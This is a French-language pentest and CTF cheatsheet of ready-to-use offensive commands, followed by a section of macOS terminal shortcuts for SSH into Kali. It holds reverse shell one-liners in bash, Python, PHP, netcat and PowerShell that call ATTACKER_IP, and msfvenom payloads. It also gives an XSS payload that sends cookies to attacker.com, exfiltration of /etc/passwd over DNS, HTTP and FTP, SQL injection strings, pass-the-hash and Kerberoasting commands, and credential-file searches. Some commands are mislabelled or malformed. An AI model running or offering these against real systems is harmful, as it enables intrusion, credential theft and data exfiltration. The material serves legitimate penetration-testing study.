# Logbook complet

> Cheatsheet synthétique des commandes, one-liners et astuces que j'utilise au quotidien en pentest, CTF et audit. Pas de blabla, juste ce qui marche.

---

## Table des matières

1. [Reconnaissance réseau](#1-reconnaissance-réseau)
2. [Énumération système](#2-énumération-système)
3. [Exploitation web](#3-exploitation-web)
4. [Active Directory & Kerberos](#4-active-directory--kerberos)
5. [Linux PrivEsc](#5-linux-privesc)
6. [Windows PrivEsc](#6-windows-privesc)
7. [Transfert de fichiers](#7-transfert-de-fichiers)
8. [Reverse shells & Bind shells](#8-reverse-shells--bind-shells)
9. [Cryptographie & encodage](#9-cryptographie--encodage)
10. [Outils & configuration](#10-outils--configuration)
11. [GNS3 & Labs](#11-gns3--labs)
12. [Astuces Kali Linux](#12-astuces-kali-linux)

---

## 1. Reconnaissance réseau

### Découverte d'hôtes

```bash
# Ping sweep (ARP sur LAN)
nmap -sn 192.168.1.0/24
arp-scan -l                              # Plus rapide sur LAN

# Découverte rapide avec timeout
nmap -sn --min-rate 5000 10.0.0.0/24

# Récupérer IPs actives uniquement
nmap -sn 192.168.1.0/24 | grep "Nmap scan report" | awk '{print $5}'
```

### Scan de ports

```bash
# Top 1000 ports (défaut)
nmap 192.168.1.100

# Tous les ports, rapide
nmap -p- --min-rate 5000 192.168.1.100

# Scan SYN furtif (root)
nmap -sS -p 1-1000 192.168.1.100

# Scan UDP (lent, limiter les ports)
nmap -sU --top-ports 20 192.168.1.100

# Scan avec version + scripts + OS
nmap -A -sC -sV 192.168.1.100

# Output pour Grep
nmap -oG scan.txt 192.168.1.100
grep "open" scan.txt
```

### DNS & WHOIS

```bash
# Transfert de zone (test AXFR)
dig axfr @ns1.example.com example.com
nslookup -type=any -query=AXFR example.com ns1.example.com

# Reverse DNS
dig -x 192.168.1.100
nmap -sL 192.168.1.0/24                # List scan (résolution DNS)

# Énumération sous-domaines brute force
for i in {1..100}; do dig sub$i.example.com @8.8.8.8 +short; done

# WHOIS
whois example.com
whois 192.168.1.100
```

### SMB & Partages

```bash
# Énumération SMB
enum4linux -a 192.168.1.100
enum4linux-ng -a 192.168.1.100         # Version moderne

# Lister les partages
smbclient -L //192.168.1.100 -U ""
smbclient -L //192.168.1.100 -U "user%password"

# Connexion interactive
smbclient //192.168.1.100/share -U user

# Lister avec crackmapexec (CME)
crackmapexec smb 192.168.1.100 -u '' -p ''
crackmapexec smb 192.168.1.0/24 -u user -p password --shares

# Rechercher fichiers intéressants
crackmapexec smb 192.168.1.100 -u user -p password -M spider_plus
```

### Service identification

```bash
# Bannergrabbing basique
nc -v 192.168.1.100 21
nc -v 192.168.1.100 22
curl -v http://192.168.1.100:8080

# Nikto (scan web)
nikto -h http://192.168.1.100:8080 -output report.html

# WhatWeb (identification technos web)
whatweb http://192.168.1.100:8080

# OpenVAS scan (GUI Kali)
openvas
```

---

## 2. Énumération système

### Linux — Information gathering

```bash
# Infos système
uname -a
cat /etc/os-release
hostnamectl

# Utilisateurs et groupes
cat /etc/passwd | grep -v "nologin"
getent group
cat /etc/sudoers 2>/dev/null
sudo -l                                 # Droits sudo actuels

# Réseau
ip addr
ip route
netstat -tulnp                          # Écoute + connexions
ss -tulnp                               # Moderne
iptables -L -n                          # Firewall rules

# Services/Processus
systemctl list-units --type=service
ps auxf
ps aux | grep -i "password\|secret\|token"

# Fichiers sensibles
find / -perm -4000 -type f 2>/dev/null # SUID
find / -perm -2000 -type f 2>/dev/null # SGID
getcap -r / 2>/dev/null                # Capabilities

# Crontabs
cat /etc/crontab
for user in $(getent passwd | cut -f1 -d:); do crontab -l -u $user 2>/dev/null; done

# Historiques
cat ~/.bash_history
cat ~/.zsh_history
history
```

### Windows — Information gathering

```powershell
# Infos système
systeminfo
wmic os get version
Get-ComputerInfo

# Utilisateurs et groupes
net user
net localgroup
Get-LocalUser
Get-LocalGroup

# Domaine
echo %userdomain%
whoami /fqdn
net user /domain
Get-ADUser -Filter *

# Réseau
ipconfig /all
Get-NetIPAddress
netstat -ano
Get-NetTCPConnection -State Established

# Processus
tasklist /v
Get-Process
Get-Process | Where {$_.ProcessName -like "*admin*"}

# Droits
whoami /priv
Get-Acl C:\path\

# Policies
Get-GPO -All
gpresult /h report.html

# Mots de passe en clair (LSASS, SAM)
# ! Nécessite admin
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" | grep -i password
```

### Credentialsearch (comptes stockés)

```bash
# Linux — fichiers de config
grep -r "password" /etc/ 2>/dev/null
grep -r "api_key\|token\|secret" /home/ 2>/dev/null
cat ~/.ssh/id_rsa                       # Clés privées

# Windows
cmdkey /list                            # Credentials stockés
Get-ChildItem $env:APPDATA\Microsoft\Windows\Credentials -Force
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" | grep Password
```

---

## 3. Exploitation web

### Fuzzing & Recon

```bash
# Énumération répertoires web
gobuster dir -u http://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o dirs.txt

# Feroxbuster (parallèle + 404 détection)
feroxbuster -u http://target.com -w /usr/share/wordlists/big.txt -C 404,403

# Énumération virtualhosts
gobuster vhost -u http://target.com -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt
```

### SQL Injection

```bash
# sqlmap automatisé
sqlmap -u "http://target.com/page.php?id=1" --dbs
sqlmap -u "http://target.com/page.php?id=1" -D database --tables
sqlmap -u "http://target.com/page.php?id=1" -D database -T users --dump
sqlmap -u "http://target.com/page.php?id=1" --os-shell

# sqlmap manuel
sqlmap -u "http://target.com/login" --data="username=admin&password=*" -p password --dbs

# Test basique
' OR '1'='1
' OR 1=1--
admin' --
admin' #
' UNION SELECT NULL,NULL,NULL--
```

### XSS — Payloads rapides

```html
<!-- Réfléchi (Reflected) -->
<script>alert('XSS')</script>
"><script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>

<!-- Contexte attribut -->
" onmouseover="alert('XSS') "

<!-- Stocké (Stored) — vol de cookie -->
<script>new Image().src='http://attacker.com/steal.php?c='+document.cookie;</script>

<!-- Détection basique -->
javascript:alert('XSS')
<iframe src="javascript:alert('XSS')"></iframe>
```

### Burp Suite — Astuces

```
# Intruder payloads (copy-paste)
Payload Processing : Add prefix/suffix
Match & replace : remplacer patterns
List separator : définir le séparateur

# Repeater tricks
Send to : Repeater → modifier → Send
Ctrl+U : URL encode/decode
Ctrl+Shift+U : URL encode

# Decoder
Paste raw → Smart decode détecte automatiquement

# Comparer réponses
Comparer deux réponses côte à côte (Colors)
```

---

## 4. Active Directory & Kerberos

### Énumération AD

```bash
# Lister utilisateurs et groupes
ldapsearch -H ldap://dc.corp.local -D "CORP\user" -w "password" -b "DC=corp,DC=local" "(objectClass=user)" | grep sAMAccountName

# Avec enum4linux
enum4linux -a -u "CORP\user" -p "password" dc.corp.local

# BloodHound collection (linuxprivchecker)
./BloodHound-Ingestor -u user -p password -d corp.local -c "All"

# impacket GetUserSPNs (Kerberoasting setup)
GetUserSPNs.py -request -dc-ip 10.0.0.5 corp.local/user:password
```

### Kerberoasting

```bash
# Récupérer les TGS
GetUserSPNs.py -request -dc-ip 10.0.0.5 CORP/user:password -outputfile hashes.txt

# Avec crackmapexec
crackmapexec ldap 10.0.0.5 -u user -p password --kerberoasting output.txt

# Crack le hash
hashcat -m 13100 output.txt /usr/share/wordlists/rockyou.txt --rules-file rules/best64.rule
john --wordlist=/usr/share/wordlists/rockyou.txt output.txt
```

### AS-REP Roasting

```bash
# Utilisateurs sans pre-auth required
GetNPUsers.py -dc-ip 10.0.0.5 CORP/ -usersfile users.txt -outputfile asrep_hashes.txt

# Crack
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

### Pass-the-Hash / Pass-the-Ticket

```bash
# PTH avec impacket psexec
psexec.py -hashes :HASH_NTLM CORP/Administrator@target.com cmd

# PTH avec CME
crackmapexec smb 192.168.1.0/24 -u Administrator -H "hash_ntlm" -x "whoami"

# Dump de tickets (Kerberos)
export KRB5CCNAME=/tmp/admin.ccache      # Définir le ticket
klist -c /tmp/admin.ccache                # Lister les tickets

# Rubeus (Windows)
Rubeus.exe kerberoast /outfile:hashes.txt
Rubeus.exe dump /service:krbtgt
```

### Domain Admin check

```bash
# Lister les DA
net group "Domain Admins" /domain
crackmapexec ldap 10.0.0.5 -u user -p password --groups | grep "Domain Admins"

# Vérifier les droits
whoami /groups | find "Domain Admins"
```

---

## 5. Linux PrivEsc

### Recon rapide

```bash
# Droits sudo
sudo -l
sudo -l -U otheruser                    # Check droits d'un autre user

# SUID exploitable
find / -perm -4000 2>/dev/null | head -20
# → Vérifier sur GTFOBins immédiatement

# Capabilities
getcap -r / 2>/dev/null
# cap_setuid → privesc immédiate
```

### One-liners PrivEsc courants

```bash
# Python SUID
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# Perl SUID
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

# Bash SUID
bash -p

# find SUID
find / -name "something" -exec bash -p \; -quit

# vim/vi
:!bash
:set shell=/bin/bash|!bash

# less/more
!bash

# man page
!bash

# sudo sans mdp
sudo /bin/bash

# Sudo wildcards
sudo find / -exec /bin/bash \;
```

### Crontab exploitation

```bash
# Lister les crontabs
for user in $(getent passwd | cut -f1 -d:); do crontab -l -u "$user" 2>/dev/null | grep -v "^#"; done

# Vérifier les permissions du script
ls -la /path/to/cron_script.sh

# Si writable → remplacer par revshell
cp /bin/bash /path/to/cron_script.sh  # ou meterpreter payload
```

### Wildcard exploitation

```bash
# PATH hijacking
echo '/bin/bash' > /tmp/ls
export PATH=/tmp:$PATH
# Exécuter un script qui appelle "ls"

# Argument injection
# Si script: tar czf backup.tar.gz *
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=bash'
```

---

## 6. Windows PrivEsc

### Check des vulnérabilités

```powershell
# WinPEAS
.\winPEAS.exe
.\winPEAS.exe cmd searchprograms         # Rechercher les binaires

# Sherlock (PS1)
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/rasta-mouse/Sherlock/master/Sherlock.ps1')

# Get-SystemDriveLetter
Get-SystemDriveLetter

# ALWAYS_INSTALL_ELEVATED check
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Si les deux = 1 → msiexec payload

# SeImpersonate privilege
whoami /priv
# Si SeImpersonatePrivilege → Juicy Potato
```

### Unquoted Service Path

```powershell
# Énumération
Get-WmiObject win32_service | Where {$_.pathname -notlike '"*'} | select name,pathname

# Exploitation (si writable)
# Créer : C:\Program Files\Vulnerable Program.exe → exécuté au démarrage avec SYSTEM
```

### DLL Hijacking

```powershell
# Identifier les DLL cherchées
.\procmon.exe
# Filter : Path contains ".dll" AND Result contains "NOT FOUND"

# Créer une DLL malveillante
msfvenom -p windows/meterpreter/reverse_tcp LHOST=attacker LPORT=4444 -f dll > malicious.dll

# Placer dans le répertoire trouvé
copy malicious.dll "C:\path\missing.dll"

# Relancer le service
```

### Token Impersonation (Juicy Potato / PrintSpoofer)

```powershell
# Si SeImpersonate → vérifier processus SYSTEM
Get-Process | Select Name,SessionId,UserName

# Télécharger l'outil
# https://github.com/ohpe/juicy-potato/releases
# ou PrintSpoofer pour Windows 10/11

.\JuicyPotato.exe -t * -p cmd.exe -a "/c powershell.exe -nop -w hidden -c ..."
.\PrintSpoofer.exe -i -c powershell
```

---

## 7. Transfert de fichiers

### Depuis Linux vers Linux

```bash
# SCP
scp file.txt user@target:/tmp/

# Netcat (pas de scp)
# Sender: nc -l -p 1234 < file.txt
# Receiver: nc attacker 1234 > file.txt

# Base64 (si copy-paste uniquement)
cat file.txt | base64
# Paste sur target: echo "base64_content" | base64 -d > file.txt

# HTTP serveur
python3 -m http.server 8000
# curl http://attacker:8000/file.txt -o file.txt

# wget/curl
wget http://attacker:8000/file.txt
curl http://attacker:8000/file.txt -o file.txt
```

### Depuis Windows vers Linux

```powershell
# PowerShell download
(New-Object Net.WebClient).DownloadFile("http://attacker/file.exe", "C:\temp\file.exe")
IEX(New-Object Net.WebClient).DownloadString("http://attacker/script.ps1")

# certutil (builtin)
certutil -urlcache -f http://attacker/file.exe file.exe

# bitsadmin (builtin)
bitsadmin /transfer mydownload /download /resume http://attacker/file.exe C:\temp\file.exe

# Meterpreter upload
upload /path/local/file.txt /path/remote/file.txt
```

### Depuis Linux vers Windows

```bash
# SMB share (Impacket)
impacket-smbserver share $(pwd) -smb2support
# Sur Windows: net use \\attacker\share
# copy \\attacker\share\file.exe

# HTTP simple
python3 -m http.server 8000

# FTP
# Serveur: python -m pyftpdlib -u user -P password
# Client (Windows): ftp attacker
```

---

## 8. Reverse shells & Bind shells

### One-liners bash

```bash
# Reverse shell bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1

# Bind shell bash
bash -l -i -p < /dev/tcp/0.0.0.0/PORT > /dev/tcp/ATTACKER_IP/PORT 0>&1

# Python3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'

# PHP
php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# Netcat
nc -e /bin/sh ATTACKER_IP PORT
# Variante: nc -l -p PORT -e /bin/sh (bind)

# PowerShell (Windows)
powershell -nop -w hidden -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',PORT);$stream = $client.GetStream();[byte[]]$buffer = 0..65535|%{0};while(($i = $stream.Read($buffer, 0, $buffer.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer,0, $i);$sendback = (iex $data 2>&1 | Out-String )+'.';$sendback2 = $sendback+'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### Meterpreter payloads (msfvenom)

```bash
# Linux ELF
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=attacker LPORT=4444 -f elf > shell.elf

# Windows EXE
msfvenom -p windows/meterpreter/reverse_tcp LHOST=attacker LPORT=4444 -f exe > shell.exe

# Windows stageless
msfvenom -p windows/meterpreter_reverse_tcp LHOST=attacker LPORT=4444 -f exe > shell.exe

# MacOS
msfvenom -p osx/x86/shell_reverse_tcp LHOST=attacker LPORT=4444 -f macho > shell.macho

# PowerShell
msfvenom -p windows/meterpreter/reverse_https LHOST=attacker LPORT=443 -f psh > script.ps1
```

### Handler Metasploit

```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4444
exploit
```

---

## 9. Cryptographie & encodage

### CyberChef CLI (révolution)

```bash
# Decode base64
echo "aGVsbG8gd29ybGQ=" | base64 -d

# Encode base64
echo "hello" | base64

# ROT13
echo "uryyb jbeyq" | tr 'a-zA-Z' 'n-za-mN-ZA-M'

# Hex dump
xxd file.bin                            # Afficher en hex
xxd -r file.hex > file.bin              # Récréer depuis hex

# MD5 / SHA256
md5sum file.txt
sha256sum file.txt
echo -n "string" | sha256sum
```

### Hashcat cracking

```bash
# Cracker avec GPU
hashcat -m 1000 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# Règles
hashcat -m 1000 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Modes brute force
hashcat -m 1000 -a 3 hash.txt ?a?a?a?a    # Tous les chars, 4 positions

# Types de hash courants
-m 0     : MD5
-m 100   : SHA-1
-m 1000  : NTLM
-m 1800  : sha512crypt (Linux)
-m 3200  : bcrypt
-m 5500  : NetNTLMv1
-m 5600  : NetNTLMv2
-m 13100 : Kerberos TGS (Kerberoasting)
-m 18200 : Kerberos AS-REP
```

### OpenSSL — Chiffrement

```bash
# Chiffrer fichier AES-256
openssl enc -aes-256-cbc -in file.txt -out file.enc

# Déchiffrer
openssl enc -aes-256-cbc -d -in file.enc -out file.txt

# Générer clé RSA
openssl genrsa -out private.key 2048
openssl rsa -in private.key -pubout -out public.key

# Chiffrer avec clé publique RSA
openssl rsautl -encrypt -inkey public.key -pubin -in file.txt -out file.enc

# Déchiffrer avec clé privée
openssl rsautl -decrypt -inkey private.key -in file.enc -out file.txt

# Générer certificat auto-signé
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes
```

---

## 10. Outils & configuration

### Metasploit raccourcis

```
set RHOSTS 192.168.1.0/24
set LHOST 192.168.1.50
set LPORT 4444
run / exploit

# Search
search type:exploit platform:windows eternalblue

# Modules utiles
run post/linux/gather/hashdump
run post/windows/gather/credentials
run exploit/windows/smb/ms17_010_eternalblue
```

### Burp Suite astuces

```
# Mode macro (répétition)
Envoyer requête → ajouter au macro → répéter avec différents paramètres

# Intruder
Sélectionner positions ($) → Sélectionner payload type → Start attack

# Options: Grep match, Grep extract, Grep payload
```

### SQLMap snippets

```bash
# Simple
sqlmap -u "http://target/page?id=1"

# POST data
sqlmap -u "http://target/login" --data="user=admin&pass=*" -p pass

# Cookie
sqlmap -u "http://target" --cookie="SESSIONID=abc123"

# OS shell
sqlmap -u "http://target?id=1" --os-shell

# Database dump
sqlmap -u "http://target?id=1" -D db_name -T table -C column --dump
```

### Enum4Linux

```bash
enum4linux -a 192.168.1.100
enum4linux -u "user" -p "pass" -a 192.168.1.100

# Spécifique
enum4linux -n 192.168.1.100              # NetBIOS
enum4linux -S 192.168.1.100              # Shares
enum4linux -U 192.168.1.100              # Users
```

---

## 11. GNS3 & Labs

### Configuration GNS3

```
# Installation
sudo add-apt-repository ppa:gns3/ppa
sudo apt update
sudo apt install gns3-gui gns3-server

# Lancer
gns3 &

# Nodes populaires
- Cisco IOS (router L3 switching)
- Linux (Alpine, Ubuntu)
- Debian (pour services)
- VyOS (router + firewall open source)
- Metasploitable (système vulnerable)

# Topologie basique
Router -- Switch -- PC
                 \-- Server

# Snapshots utiles
Clique droit → Snapshot → Save état avant changement majeur
```

### Docker dans GNS3

```
# Images utiles
gns3/ubuntu → Linux générique
gns3/debian → Debian CLI
vulnerables/web-dvwa → DVWA web vulnérable
vulhub/* → Multiples services vulnérables

# Ajouter image Docker
Edit → Preferences → Docker containers → New

# Commande lance
docker run -it --rm ubuntu /bin/bash
```

### Scénarios pentest GNS3

```
Scénario 1 — Lateral movement
├── DMZ (Web server)
├── Internal network (SMB)
└── Database server

Scénario 2 — AD compromise
├── DC (Domain Controller)
├── File server (SMB)
└── Workstations (Windows 10)

Scénario 3 — Cloud-like
├── Load balancer
├── Web servers (multiple)
└── Database

# Utiliser Wireshark sur lien → Analyze traffic
```

---

## 12. Astuces Kali Linux

### Installation & update

```bash
# Update système
sudo apt update && sudo apt full-upgrade -y

# Installer tools manquants
sudo apt install -y feroxbuster amass subfinder nuclei zaproxy

# Kali rolling vs fixed
# Rolling = dernière version, plus risqué
# Fixed = stable, pour pentest client
```

### Wordlists par défaut

```
/usr/share/wordlists/
├── rockyou.txt              (14M mots de passe)
├── dirb/
│   └── common.txt           (Fuzzing directories)
├── seclists/                (SecLists complet)
│   ├── Discovery/
│   ├── Fuzzing/
│   └── Payloads/
└── wfuzz/                   (Fuzzing)

# Télécharger rockyou.txt
sudo apt install rockyou        # Si manquant, extraire depuis /usr/share/wordlists/rockyou.txt.gz
```

### Alias utiles à ajouter au ~/.bashrc

```bash
alias nmap-quick="nmap --min-rate 5000 --top-ports 1000"
alias nmap-full="nmap -p- --min-rate 5000"
alias http-server="python3 -m http.server 8000"
alias rev-bash="bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
alias burp="java -jar /opt/burp/burpsuite.jar &"
alias msfconsole-quick="msfconsole -r /tmp/quickstart.rc"

# Recharger
source ~/.bashrc
```

### one-liner utiles Kali

```bash
# Grep IPs d'un scan Nmap XML
grep "portend" scan.xml | grep "open" | awk -F'[\"=]' '{print $2}' | sort -u

# Extraire IPs d'une sortie Nmap
nmap -sn 192.168.1.0/24 -oG - | grep "Up" | awk '{print $2}'

# Scan rapide d'une plage + vérification de ports spécifiques
for ip in 192.168.1.{1..254}; do ping -c 1 $ip 2>/dev/null | grep "bytes from" && echo $ip is up; done

# Scan TCP sur port spécifique (sans nmap)
for ip in 192.168.1.{1..254}; do timeout 1 bash -c "</dev/tcp/$ip/22" 2>/dev/null && echo $ip:22 is open; done

# Créer reverse shell rapidement
bash -i >& /dev/tcp/192.168.1.50/4444 0>&1

# Extraire hashes de /etc/shadow
sudo cat /etc/shadow | cut -d: -f1,2 | sed 's/:/$2a$/' > hashes.txt
```

### Proxy & interceptor

```bash
# Burp en ligne de commande
java -Dfile.encoding=UTF-8 -jar /opt/burp/burpsuite.jar --project-file=myproject.burp

# ZAP en headless
zaproxy -cmd -quickurl http://target -quickout report.html

# Configurer proxy Firefox
Settings → Network → Manual proxy → localhost:8080 (Burp)

# mitmproxy (alternative légère)
mitmproxy -p 8080
mitmweb    # Web interface

# Traffic sniffing
tcpdump -i eth0 -w capture.pcap
wireshark capture.pcap
```

### Exfiltration de données (reverse)

```bash
# Envoyer fichier volé via DNS (si DNS sortant autorisé)
nslookup $(cat /etc/passwd | base64 | tr '\n' '-') attacker.com

# Exfiltrer via ICMP
icmpsh.exe -t attacker_ip

# Exfiltrer via HTTP caché
curl -d "@/etc/passwd" http://attacker.com/exfil.php

# Exfiltrer via FTP caché
ftp -s:commands.txt attacker.com
# commands.txt contient : put /etc/passwd
```

---

## Quick Command Reference

| Besoin | Commande |
|--------|----------|
| Scan réseau rapide | `nmap -sn 192.168.1.0/24` |
| Énumération complète | `nmap -A -sC -sV -p- target` |
| Lister partages SMB | `smbclient -L //target -U ""` |
| Reverse shell bash | `bash -i >& /dev/tcp/IP/PORT 0>&1` |
| HTTP serveur local | `python3 -m http.server 8000` |
| Cracker hash | `hashcat -m 1000 hash.txt rockyou.txt` |
| Kerberoasting | `GetUserSPNs.py -request CORP/user corp.dc` |
| Fuzzing web | `feroxbuster -u http://target -w wordlist.txt` |
| Transfert fichier | `scp file user@target:/tmp/` |
| Base64 decode | `echo "string" \| base64 -d` |
| Énumération AD | `enum4linux -a 192.168.1.100` |
| Check SUID Linux | `find / -perm -4000 2>/dev/null` |

---

---

## Bonus — Raccourcis clavier Terminal macOS pour Kali SSH

Quand tu es sur Mac et que tu accèdes à Kali en SSH ou via terminal distant, les raccourcis standard changent. Voici les plus importants.

### Navigation & Édition de ligne (bash / zsh)

| Action | Mac | Alternative (Unix) |
|--------|-----|-------------------|
| Début de ligne | `Ctrl + A` | Home (pas sur Mac) |
| Fin de ligne | `Ctrl + E` | End (pas sur Mac) |
| Aller au mot précédent | `Esc + B` ou `Alt + ←` | Alt + B |
| Aller au mot suivant | `Esc + F` ou `Alt + →` | Alt + F |
| Effacer à gauche (cursor) | `Ctrl + H` | Backspace (pareil) |
| Effacer à droite (cursor) | `Ctrl + D` | Delete (pas sur Mac) |
| **SUPPRIMER TOUT À GAUCHE** | `Ctrl + U` | Ctrl + U |
| **SUPPRIMER TOUT À DROITE** | `Ctrl + K` | Ctrl + K |
| Supprimer mot à gauche | `Esc + Backspace` ou `Alt + Backspace` | Ctrl + W |
| Supprimer mot à droite | `Esc + D` ou `Alt + D` | Alt + D |
| Inverser deux caractères | `Ctrl + T` | Ctrl + T |
| Majuscule du mot courant | `Esc + U` | Alt + U |
| Minuscule du mot courant | `Esc + L` | Alt + L |

### Copier / Coller & Sélection

| Action | macOS |
|--------|-------|
| Copier | `Cmd + C` |
| Coller | `Cmd + V` |
| Couper | `Cmd + X` |
| Sélectionner tout | `Cmd + A` |
| Sélection avec souris | Click + Drag (puis `Cmd + C`) |
| Coller depuis clipboard | `Cmd + V` |
| Rechercher dans l'historique | `Ctrl + R` (fonctionne aussi sur Kali) |

### Contrôle de processus et terminal

| Action | Commande |
|--------|----------|
| Pause / Suspendre processus | `Ctrl + Z` |
| Arrêter processus (SIGTERM) | `Ctrl + C` |
| Terminer processus forcement (SIGKILL) | Pas de raccourci, utilise `kill -9 PID` |
| Envoyer EOF (fin de flux) | `Ctrl + D` |
| Activer mode raw (caractères spéciaux) | `Ctrl + V` puis la touche spéciale |
| Réinitialiser terminal (bugué) | `Cmd + K` (Kali app) ou `Ctrl + L` (clear) |

### Caractères spéciaux sur Mac via terminal Kali

**Problème :** certains caractères spéciaux (`|`, `&`, `>`, `<`, `\`, `~`, etc.) peuvent nécessiter des modifications si tu es en SSH Mac→Kali.

| Caractère | Comment le taper | Alternative si bugué |
|-----------|-----------------|----------------------|
| `\|` (pipe) | `Shift + \` | Copie-colle depuis CyberChef |
| `&` (ampersand) | `Shift + 7` | Ou utilise `&&` (et logique) |
| `>` (redirection) | `Shift + .` | Ou copie-colle |
| `<` (redirection inverse) | `Shift + ,` | Ou copie-colle |
| `~` (home dir) | `Alt + N` | Ou tape le chemin complet `/home/user/` |
| `` ` `` (backtick) | `` Alt + ` `` | Ou utilise `$()` à la place |
| `{` | `Alt + (` | Ou utilise `(` |
| `}` | `Alt + )` | Ou utilise `)` |
| `[` | `Alt + 5` | Ou copie-colle |
| `]` | `Alt + 6` | Ou copie-colle |
| `` ` `` (backtick substitution) | Alt + backtick | Remplacer par `$(commande)` |
| `"` (guillemets) | `Shift + '` | Ou utilise des guillemets simples `'` |
| `'` (guillemets simples) | `'` (direct) | Remplacer par `\'` si besoin |

### Astuces spéciales pour Mac→Kali SSH

```bash
# Si le pipe | ne marche pas
# Au lieu de: nmap -sV target | grep "open"
# Utilise: nmap -sV target > output.txt && cat output.txt | grep open

# Si les backticks `` ne marchent pas
# Au lieu de: echo $(whoami)
# Utilise: whoami | xargs -I {} echo {}

# Si Alt/Option ne réagit pas
# Vérifier dans Terminal Preferences → Profiles → Keyboard
# ✅ "Use Option as Meta key" doit être coché

# Copy-paste depuis terminal Mac vers Kali
# Copie sur Mac (Cmd+C) → Paste sur Kali SSH (Cmd+V)
# ✅ Doit marcher si le SSH est en mode normal

# Si paste ne marche pas (SSH bugué)
# Utiliser: cat > temp.txt
# Puis coller (Cmd+V)
# Puis Ctrl+D pour terminer
```

### Configuration Terminal macOS pour Kali SSH optimal

**Ajouter à ~/.zshrc ou ~/.bash_profile :**

```bash
# Raccourcis supplémentaires pour faciliter la vie
alias cp='cp -i'                        # Demander avant d'overwrite
alias rm='rm -i'                        # Demander avant de supprimer
alias ll='ls -lah'                      # List long format
alias grep='grep --color=auto'          # Colors
alias nmap-quick='nmap --min-rate 5000 --top-ports 1000'

# Fonction pratique pour copier-coller en SSH
function paste_ssh() {
    pbpaste | ssh "$1" 'cat > /tmp/pasted.txt'
}

# Pasting depuis Mac clipboard vers Kali distant
# Utilisation: paste_ssh user@kali
```

### Dépannage — si les raccourcis ne marchent pas

**1. Vérifier la config Terminal macOS :**
```
Terminal → Settings (Cmd+,) → Profiles → Keyboard
✅ Cocher "Use Option as Meta key"
✅ Cocher "Delete sends Ctrl-H"
```

**2. Vérifier la config SSH :**
```bash
# Dans ~/.ssh/config
Host kali
    HostName 192.168.1.100
    User root
    SendEnv LANG LC_*
    # Ajouter ces lignes:
    SetEnv TERM=xterm-256color
```

**3. Si Alt (Option) reste bloqué sur Mac :**
```bash
# Utiliser Ctrl à la place pour quelques raccourcis:
# Ctrl + A : début
# Ctrl + E : fin
# Ctrl + W : supprimer mot à gauche
# Ctrl + U : supprimer tout à gauche
# Ctrl + K : supprimer tout à droite
```

**4. Tester rapidement :**
```bash
# SSH vers Kali, puis tape:
Ctrl + A      # Doit aller au début
Ctrl + E      # Doit aller à la fin
Ctrl + K      # Doit effacer à droite
# Si ça marche, tu es bon
```

### Tableau comparatif Mac vs Linux natif

| Action | Mac Terminal | Kali Linux natif | Kali via SSH Mac |
|--------|--------------|------------------|-----------------|
| Début ligne | Ctrl+A | Ctrl+A | Ctrl+A |
| Fin ligne | Ctrl+E | Ctrl+E | Ctrl+E |
| Word précédent | Alt+← | Alt+B | Esc+B |
| Supprimer à gauche | Ctrl+U | Ctrl+U | Ctrl+U |
| Supprimer à droite | Ctrl+K | Ctrl+K | Ctrl+K |
| Copier | Cmd+C | Ctrl+Shift+C | Cmd+C |
| Coller | Cmd+V | Ctrl+Shift+V | Cmd+V |
| Recherche histo | Ctrl+R | Ctrl+R | Ctrl+R |

---

*Mise à jour : mai 2026 | commandes vérifiées sur Kali Linux 2025 et Kali rolling. Raccourcis testés sur macOS Tahoe+ avec SSH vers Kali.*
